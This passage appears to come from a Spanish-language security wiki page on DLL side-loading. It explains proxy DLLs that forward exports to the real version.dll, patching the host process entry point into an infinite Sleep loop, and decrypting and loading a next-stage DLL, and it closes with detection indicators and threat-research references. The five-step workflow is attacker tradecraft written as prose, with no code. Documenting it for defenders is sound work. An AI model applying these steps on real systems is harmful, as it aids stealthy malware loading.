Algunas cadenas de carga lateral de DLL incorporan **medidas de estabilidad** para que el proceso anfitrión legítimo permanezca activo el tiempo suficiente para cargar limpiamente las fases posteriores, en lugar de fallar después de que se cargue la DLL maliciosa.<sup>[[11]](#references)</sup>

Patrón observado
- Colocar un EXE de confianza junto a una DLL maliciosa con el nombre de dependencia esperado, como `version.dll`.
- La DLL maliciosa **redirige mediante un proxy todas las exportaciones esperadas** a la DLL real del sistema (por ejemplo, `%SystemRoot%\\System32\\version.dll`), de modo que la resolución de importaciones sigue funcionando y el proceso anfitrión continúa operativo.
- Tras cargarse, la DLL maliciosa **modifica el punto de entrada del proceso anfitrión** para que el hilo principal entre en un bucle infinito de `Sleep`, en lugar de salir o ejecutar rutas de código que terminarían el proceso.
- Un nuevo hilo realiza el trabajo malicioso propiamente dicho: descifra el nombre o la ruta de la DLL de la siguiente fase (RC4/XOR son habituales) y luego la inicia con `LoadLibrary`.

Por qué importa
- El proxy de DLL convencional conserva la compatibilidad con la API, pero no garantiza que el proceso anfitrión permanezca activo el tiempo suficiente para las fases posteriores.
- Mantener el hilo principal en `Sleep(INFINITE)` es una forma sencilla de mantener residente el proceso firmado mientras el loader realiza el descifrado, la preparación de fases o el arranque de la conexión de red en un hilo de trabajo.
- Buscar únicamente un `DllMain` sospechoso puede pasar por alto este patrón si el comportamiento de interés se produce después de modificar el punto de entrada del proceso anfitrión e iniciar un hilo secundario.

Flujo de trabajo mínimo
1. Copiar el EXE anfitrión firmado y determinar qué DLL resuelve desde el directorio local.
2. Crear una DLL proxy que exporte las mismas funciones y las reenvíe a la DLL legítima.
3. En `DllMain(DLL_PROCESS_ATTACH)`, crear un hilo de trabajo.
4. Desde ese hilo, modificar el punto de entrada del proceso anfitrión o la rutina de inicio del hilo principal para que entre en un bucle con `Sleep`.
5. Descifrar el nombre o la configuración de la DLL de la siguiente fase y llamar a `LoadLibrary`, o cargar el payload mediante manual mapping.

Indicadores para la defensa
- Procesos firmados que cargan `version.dll` u otras bibliotecas igualmente comunes desde su propio directorio de aplicación en lugar de `System32`.
- Modificaciones de memoria en el punto de entrada del proceso poco después de cargar la imagen, especialmente saltos o llamadas redirigidos a `Sleep`/`SleepEx`.
- Hilos creados por una DLL proxy que llaman inmediatamente a `LoadLibrary` sobre una segunda DLL cuyo nombre se ha descifrado.
- DLL proxy que reproducen todas las exportaciones, colocadas junto a ejecutables de proveedores en directorios de preparación con permisos de escritura, como `ProgramData`, `%TEMP%` o rutas de archivos descomprimidos.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Red Canary – Análisis de inteligencia: enero de 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - Escalada de privilegios mediante TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store - TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: secuestro de DLL](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Secuestro de DLL en Windows. Ejemplo sencillo en C.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore despliega nuevo malware dirigido a Europa](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: cuando el secuestro de DLL se encuentra con los asistentes de Windows](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals Process Monitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Dobles digitales: anatomía de campañas de suplantación en evolución que distribuyen Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Intereses convergentes: análisis de grupos de amenazas dirigidos contra un gobierno del Sudeste Asiático](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Dentro de Ink Dragon: revelación de la red de retransmisión y el funcionamiento interno de una operación ofensiva sigilosa](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – La puerta trasera Chrysalis: análisis en profundidad del conjunto de herramientas de Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → cadena de secuestro de DLL](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Seguimiento de las campañas de espionaje de 2026 del APT iraní Screening Serpens](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – Elemento `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – Elemento `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – Elemento `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – Elemento `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – Elemento `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – Elemento `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Rápido y furioso: operaciones de Nimbus Manticore durante el conflicto iraní](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Acciones de tareas](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 se dirige contra gobiernos e infraestructuras críticas del Sudeste Asiático](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Reconstrucción y detección del secuestro del orden de búsqueda de DLL de Windows con Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Creación de bibliotecas nativas con Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Exportaciones nativas con Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Orden de búsqueda de bibliotecas de vínculos dinámicos](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – Formato PE](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Descubrimiento de una variante de SectopRAT integrada en software legítimo](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Robo de LIGHTSHOW (primera parte)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operación FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – NetamLoader: framework de carga de .NET basado en XAML](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks secuestra el mecanismo de promoción de marca de Sogou Input Method](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
